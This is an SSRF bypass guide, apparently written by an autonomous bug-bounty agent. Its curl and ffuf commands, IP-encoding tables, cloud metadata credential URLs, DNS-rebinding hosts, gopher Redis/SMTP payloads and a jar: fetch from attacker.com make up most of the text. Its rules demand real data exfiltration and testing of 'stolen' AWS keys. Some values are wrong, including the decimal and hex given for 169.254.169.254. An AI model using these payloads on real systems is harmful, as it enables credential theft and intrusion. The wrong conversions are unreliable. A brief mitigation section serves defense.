# SSRF Detection & Bypass Techniques

**Category:** Web Application
**Sub-Category (if any):** Server-Side Request Forgery
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Functionality that accepts URLs (webhooks, proxies, file fetchers, PDF generators) is required. Permission to test blind outbound connections via Burp Collaborator or interactsh is mandatory.
- Legal note: [Reference to internal rule]^[Rule-7.6]

## 2. Overview
Server-Side Request Forgery (SSRF) occurs when an attacker controls the target URL of an outbound request made by the server — through parameters like `?url=`, `?file=`, `?load=`, or POST body fields. Impact ranges from internal port scanning and cloud metadata access to remote code execution via protocol smuggling. Modern defenses employ IP denylists, DNS pinning, and protocol allowlists, requiring a systematic bypass methodology. This guide covers IP encoding bypasses, DNS rebinding, protocol smuggling, and cloud metadata endpoints. [Rule-3.2] applies: never report SSRF as theoretical — always demonstrate a tangible impact.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| curl | v7.68 | `apt-get install curl` | [Link][^curl-source] |
| Burp Suite Pro | v2024.1 | Download from portswigger.net | [Link][^burp-source] |
| interactsh-client | v1.1.0 | `go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest` | [Link][^interactsh-source] |
| ffuf | v2.0.0 | `go install github.com/ffuf/ffuf/v2@latest` | [Link][^ffuf-source] |

## 4. Step-by-Step Procedure

### Step 1 — Discovery

Identify all parameters and endpoints that accept URLs:

```bash
# Use ffuf parameter discovery on common SSRF-prone parameters
ffuf -w params.txt -u "https://target.com/FUZZ?url=http://oastify.com" -mr "oastify"
```

Common SSRF-prone parameters: `url`, `file`, `load`, `src`, `target`, `endpoint`, `proxy`, `callback`, `data`, `link`, `page`, `include`, `document`, `folder`, `path`, `dest`, `redirect`, `uri`, `request`, `to`, `out`, `view`, `dir`, `show`, `navigation`, `open`, `source`, `image_url`, `img_url`, `webhook`, `notify`, `return_url`, `submit_url`, `q`, `s`, `search`.

### Step 2 — Blind SSRF Detection (Out-of-Band)

```bash
# Start interactsh listener
interactsh-client -v

# In another terminal, send payload:
curl -X POST "https://target.com/fetch" -d 'url=http://BLIND-SUBDOMAIN.oastify.com'
```

If you receive a DNS + HTTP callback, SSRF is confirmed. Now proceed to bypass techniques.

### Step 3 — IP Encoding Bypass Table

When `127.0.0.1`, `10.*`, `172.16-31.*`, `192.168.*`, and `169.254.*` are blocked, use these representations:

| Technique | Encoding | Example Payload | Notes |
|-----------|----------|-----------------|-------|
| **Decimal / DWORD** | Convert IP to 32-bit int | `http://2130706433/` | `127.0.0.1` → `(127<<24)+(0<<16)+(0<<8)+1 = 2130706433` |
| **Hex (padded)** | 8 hex digits | `http://0x7F000001/` | 127.0.0.1 → `0x7F000001` |
| **Hex (short)** | No leading zeros | `http://0x7F.0x0.0x0.0x1/` | Also `http://0x7F.0x1/` |
| **Octal** | 4 octets | `http://0177.0.0.01/` | Leading zero triggers octal parse in many libc implementations |
| **Octal (short)** | 2 octets | `http://0177.0.0.01/` | See above |
| **IPv6 mapped** | `::ffff:a.b.c.d` | `http://[::ffff:127.0.0.1]/` | `::ffff:10.0.0.1` for private blocks |
| **IPv6 compressed** | `::1` | `http://[::1]/` | Localhost IPv6 |
| **Short IP** | Drop octets | `http://127.1/` | Most resolvers treat as `127.0.0.1` |
| **Malformed octal** | `0` prefix | `http://0/` | `0.0.0.0` or localhost in some environments |
| **DNS to internal** | Custom domain → 127.0.0.1 | `http://localtest.me/` | `localtest.me` → `127.0.0.1`; also `readme.localtest.me` |
| **DNS rebinding** | TTL=0 double A record | `http://rebind.example.com/` | First resolve → allowed IP, second → internal IP (see Step 5) |

More examples for common internal addresses:
```
10.0.0.1       → 167772161 (decimal), 0x0A000001 (hex)
172.16.0.1     → 2886729729 (decimal), 0xAC100001 (hex)
192.168.1.1    → 3232235777 (decimal), 0xC0A80101 (hex)
169.254.169.254 → 2886729984 (decimal), 0xA9FE A9FE (hex)
```

### Step 4 — Cloud Metadata Endpoints

Attempt these after IP restrictions are bypassed:

**AWS:**
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
http://169.254.169.254/latest/user-data
```

**GCP:**
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Required header: Metadata-Flavor: Google
```

**Azure:**
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
# Required header: Metadata: true
```

**DigitalOcean:**
```
http://169.254.169.254/metadata/v1.json
```

**Alibaba Cloud:**
```
http://100.100.100.200/latest/meta-data/
```

**OpenStack / Kubernetes:**
```
http://169.254.169.254/openstack/
http://169.254.169.254/latest/meta-data/local-hostname
```

> **Tip:** The header-based metadata endpoints (GCP, Azure) may require sending a custom header with the SSRF request. If the vulnerable application allows header injection, use CRLF (`%0d%0aMetadata-Flavor:%20Google`).

### Step 5 — DNS Rebinding

Use a DNS-rebinding service (e.g., rebind.it, rbndr.us, 1u.ms):
```
http://7f000001.8ef3b4.rebind.it/
http://make-127.0.0.1-rebind-169.254.169.254-rr.1u.ms/
```

The first DNS response returns a safe IP (passes allowlist check), the second returns the internal target IP after the application re-resolves. [Rule-3.2] requires you to demonstrate actual data exfiltration, not just the DNS rebind itself.

### Step 6 — Protocol Smuggling

If HTTP(S) is blocked, try alternative URL schemes:

| Scheme | Example | Use Case |
|--------|---------|----------|
| `file://` | `file:///etc/passwd` | Local file read |
| `file://` | `file:///proc/1/environ` | Environment variables |
| `gopher://` | `gopher://127.0.0.1:6379/_*2%0d%0a...` | Redis command injection |
| `gopher://` | `gopher://127.0.0.1:25/_EHLO%20localhost` | SMTP smuggling |
| `dict://` | `dict://127.0.0.1:6379/INFO` | Redis info |
| `dict://` | `dict://127.0.0.1:11211/STATS` | Memcached stat |
| `ftp://` | `ftp://anonymous:pass@127.0.0.1:21/` | FTP interaction |
| `ldap://` | `ldap://127.0.0.1:389/` | LDAP query |
| `jar://` | `jar:http://attacker.com/payload.jar!/` | Java protocol handler |

### Step 7 — Internal Port Scanning via SSRF

```bash
# Brute-force common internal ports
for port in 22 80 443 3306 5432 6379 8080 8443 9200 11211 27017; do
  curl -s "http://target.com/proxy?url=http://127.0.0.1:$port" \
    -w "%{http_code}" -o /dev/null && echo " :$port"
done
```

## 5. Verification & Validation
- **Blind SSRF:** Confirm outbound DNS/HTTP callback received on interactsh or Burp Collaborator.
- **Metadata exfiltration:** AWS IAM credentials retrieved in full JSON. Verify they are valid with `aws sts get-caller-identity --profile stolen`.
- **Local file read:** Content of `/etc/passwd` or `/proc/1/environ` returned in response body.
- **Protocol smuggling:** Use `gopher` to send a Redis `SLAVEOF` command and replicate the Redis DB to your server — proves RCE chaining potential.

## 6. Impact Assessment
- **CWE:** CWE-918 (Server-Side Request Forgery)
- **CVSS:** ranges from 6.5 (Medium, blind SSRF with no meaningful data returned) to 9.1 (Critical, cloud metadata access with IAM credential exfiltration). Typical SSRF → cloud access chain: CVSS 8.3.
- **Real-world consequences:** SSRF to cloud metadata is the single most impactful vulnerability class in cloud-hosted bug bounty programs. AWS IAM keys obtained via SSRF have been used to: compromise S3 buckets containing PII data, hijack Route53 DNS records, and spawn cryptominer EC2 instances. Capital One breach (2019) — SSRF to metadata service.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Implement an allowlist of permitted outbound destinations (no denylists). Use URL parsing libraries that reject IP-literals (force DNS-only resolution). Block `169.254.0.0/16`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `0.0.0.0/8` at the network firewall level.
- **Long-term:** Run all outbound HTTP requests through a dedicated proxy that enforces allowlist rules. Remove the SSRF functionality entirely if not business-critical. Use IMDSv2 (AWS) which requires session-oriented token requests.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.6 | SSRF impact chain — must demonstrate actual data exfiltration or tangible impact, not just SSRF |
| Rule-3.2 | Never hunt theoretical — do not report SSRF without proof of real impact |

## 9. References
[^1]: OWASP SSRF. https://owasp.org/www-community/attacks/Server_Side_Request_Forgery. Accessed 2026-07-06.
[^2]: HackTricks — SSRF Bypasses. https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery. Accessed 2026-07-06.
[^3]: PortSwigger — SSRF Cheat Sheet. https://portswigger.net/web-security/ssrf. Accessed 2026-07-06.
[^4]: AWS Security — Defense in Depth for SSRF. https://aws.amazon.com/blogs/security/defense-in-depth-for-server-side-request-forgery-ssrf/. Accessed 2026-07-06.
[^5]: GCP — Using the Metadata server. https://cloud.google.com/compute/docs/metadata/overview. Accessed 2026-07-06.
[^6]: Azure — Azure Instance Metadata Service. https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service. Accessed 2026-07-06.
[^curl-source]: https://curl.se
[^burp-source]: https://portswigger.net/burp
[^interactsh-source]: https://github.com/projectdiscovery/interactsh
[^ffuf-source]: https://github.com/ffuf/ffuf
[^Rule-7.6]: SSRF findings must demonstrate a clear impact chain (e.g., metadata credential exfiltration, internal service compromise).
[^Rule-3.2]: Do not report vulnerability classes without demonstrating practical exploitation and real impact.
